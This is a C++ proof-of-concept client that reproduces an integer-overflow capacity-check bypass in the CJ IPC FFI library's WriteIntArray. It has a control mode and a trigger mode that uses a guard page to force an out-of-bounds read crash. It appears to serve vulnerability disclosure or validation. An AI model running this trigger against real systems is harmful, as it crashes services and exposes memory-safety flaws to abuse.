/* Real-library client for CJ IPC write-array capacity-check integer overflow.
 *
 * Target: real libcj_ipc_ffi.z.so
 *   FfiRpcMessageSequenceImplCreate()
 *   FfiRpcMessageSequenceImplWriteIntArray(int64_t id, CJIntArray value, int32_t* errCode)
 *
 * CJIntArray.len is uint32_t.  CJ_WriteIntArray computes the capacity check as
 *   CheckWriteCapacity(BYTE_SIZE_32 * (value.len + 1))
 * where (value.len + 1) is evaluated in uint32_t and wraps to 0 for
 * len = 0xFFFFFFFF, so the capacity check is bypassed.  The following loop
 * then iterates up to UINT32_MAX and reads value.data[i] out of bounds.
 *
 * Trigger places the single valid element at the last 4 bytes of an mmap'ed
 * page whose successor page is PROT_NONE; iteration i=1 reads into the guard
 * page -> SIGSEGV inside CJ_WriteIntArray.
 *
 *   ./client <lib> control  -> len=2 valid stack array, returns normally
 *   ./client <lib> trigger  -> len=UINT32_MAX, guard page after data[0]
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <sys/mman.h>
#include <unistd.h>
#include <cstdint>
#include <cstdio>
#include <cstring>

struct CJIntArray {
    int32_t* data;
    uint32_t len;
};

using CreateFn = int64_t (*)();
using WriteIntArrayFn = void (*)(int64_t, CJIntArray, int32_t*);

int main(int argc, char** argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s <lib> <control|trigger>\n", argv[0]);
        return 2;
    }
    const bool control = (strcmp(argv[2], "control") == 0);
    void* h = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (h == nullptr) {
        fprintf(stderr, "[run] dlopen failed: %s\n", dlerror());
        return 2;
    }
    auto create = reinterpret_cast<CreateFn>(dlsym(h, "FfiRpcMessageSequenceImplCreate"));
    auto writeIntArray = reinterpret_cast<WriteIntArrayFn>(
        dlsym(h, "FfiRpcMessageSequenceImplWriteIntArray"));
    if (create == nullptr || writeIntArray == nullptr) {
        fprintf(stderr, "[run] dlsym failed: %s\n", dlerror());
        return 2;
    }
    int64_t id = create();
    int32_t err = -1;
    if (control) {
        int32_t data[2] = { 0x11223344, 0x55667788 };
        CJIntArray arr = { data, 2 };
        fprintf(stderr, "[run] control WriteIntArray(id=%lld, data=%p, len=%u)\n",
            static_cast<long long>(id), static_cast<void*>(arr.data), arr.len);
        fflush(stderr);
        writeIntArray(id, arr, &err);
        fprintf(stderr, "[run] returned err=%d\n", err);
        fflush(stderr);
        return 0;
    }
    long pageSize = sysconf(_SC_PAGESIZE);
    uint8_t* region = static_cast<uint8_t*>(mmap(nullptr, 2 * pageSize,
        PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0));
    if (region == MAP_FAILED) {
        perror("mmap");
        return 2;
    }
    if (mprotect(region + pageSize, pageSize, PROT_NONE) != 0) {
        perror("mprotect");
        return 2;
    }
    int32_t* last = reinterpret_cast<int32_t*>(region + pageSize - sizeof(int32_t));
    *last = 0x41424344;
    CJIntArray arr = { last, 0xFFFFFFFFu };
    fprintf(stderr, "[run] trigger WriteIntArray(id=%lld, data=%p (last 4 bytes of RW page), len=%u)\n",
        static_cast<long long>(id), static_cast<void*>(arr.data), arr.len);
    fflush(stderr);
    writeIntArray(id, arr, &err);
    fprintf(stderr, "[run] returned err=%d\n", err);
    fflush(stderr);
    return 0;
}
